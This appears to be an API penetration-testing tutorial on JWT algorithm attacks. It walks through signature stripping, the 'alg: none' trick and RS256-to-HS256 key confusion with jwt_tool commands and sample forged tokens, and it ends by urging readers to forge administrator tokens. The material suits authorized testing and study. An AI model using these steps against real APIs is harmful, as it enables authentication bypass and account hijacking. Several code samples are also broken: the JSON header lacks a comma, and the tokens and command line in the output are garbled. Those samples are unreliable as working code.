# The Algorithm Switch Attack
There is a chance the API provider isn’t checking the JWTs properly. One of the first things you should try is sending the JWT without including the signature.This can be done by erasing the signature altogether and leaving the last period in place, like this

```http
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJoYWNrYXBpcy5pbyIsImV4cCI6IDE1ODM2Mzc0ODgsInVzZ
XJuYW1lIjoiU2N1dHRsZXBoMXNoIiwic3VwZXJhZG1pbiI6dHJ1ZX0.
```

If this isn't successful , Attempt to alter the algorithm  header field to "none". Decode the JWT, updating the flag "alg" value to "none" , base64 encode the header and send it to the provider. If successful, picot to none attack.

```http
{
"alg": "none"
"typ": "JWT"
}
```

You can use the JWT_Tool to create a variety of tokens with the alg set to "none":

```bash
jwt_tool <JWT_Token> -X a
```

Using this command will automatically create several JWTs that have different forms of "no algorithm" applied

A more likely scenario than the provider accepting no alg is that they accept multiple algorithms. For example if the provider uses RS256 but doesn't limit the acceptable values, We could alter the algorithm to HS256. This is useful, as RS256 is an asymmetric encryption scheme, meaning we need both providers private key in order to accurately hash the JWT signature. Meanwhile, HS256 is symmetric encryption only one key is used for both the signature and the verification of the token.

>**If you can discover the providers RS256 public key and then switch the algorithm from RS256 to HS256, there is a chance you may be able to leverage the RS256 public key as the HS256 key.**
>
>The JWT_Tool makes this attack a bit easier. It uses the format:
```bash
jwt_tool <JWT_Token> -X k -pk public key.pem
#as shown blow. You will need to save the captured public key as a file on your attacking machine
```

```bash
jwt_tool eyJBeXAiOiJKV1QiLCJhbGciOiJSUZI1Ni 19.eyJpc3MiOi JodHRwOlwvxC9kZW1vLnNqb2VyZGxhbm
drzwiwZXIubmxcLyIsIm1hdCI6MTYYCJkYXRhIjp7ImhlbGxvijoid29ybGQifx0.MBZKIRF_MvG799nTKOMgdxva
_S-dqsVCPPTR9N9L6q2_10152pHq2YTRafwACdgyhR1A2Wq7wEf4210929BTWsVk19_XkfyDh_Tizeszny_
GGsVzdb103NCITUEjFRXURJ0-MEETROOC-TWB8n6wOTOjWA6SLCEYANSKWaJX5XvBt6HtnxjogunkVz2sVp3
VFPevfLUGGLADKYBphfumd7jkh80ca2lvs8TagkQyCnXq5VhdZsoxkETHwe_n7POBISAZYSMayihlweg -x k-pk
public-key-pem
Original JWT:
File loaded: public-key. pem
jwttool_563e386e825d299e2fc@aadaeec25269 - EXPLOIT: Key-Confusion attack (signing using the
Public key as the HMAC secret)
(This will only be valid on unpatched implementations of JWT.)
[+] ey JoexAiOiJK1QiLCJhbGciOiJIUZI1NiJ9.eyJpc3MiOiJodHRwOi8vZGVtby5zam91cmRsYW5na2VtcGVy
LmSsLyIsIm1hdCI6MTYyNTc4NzkzOSwizhlbGxvIjoid29ybGQifxo.gyti NhqYsSiDIn10e-6-6SfNPJle
-9EZbJZjhaa30
```

>Once you run this command, JWT_Tool will provide you with a new token to use against the API provider. If the provider is vulnerable, You will be able to hijack other tokens since you have the key required to sign tokens. Try repeating the process, this time creating a new token based on other API users, especially administrative ones.

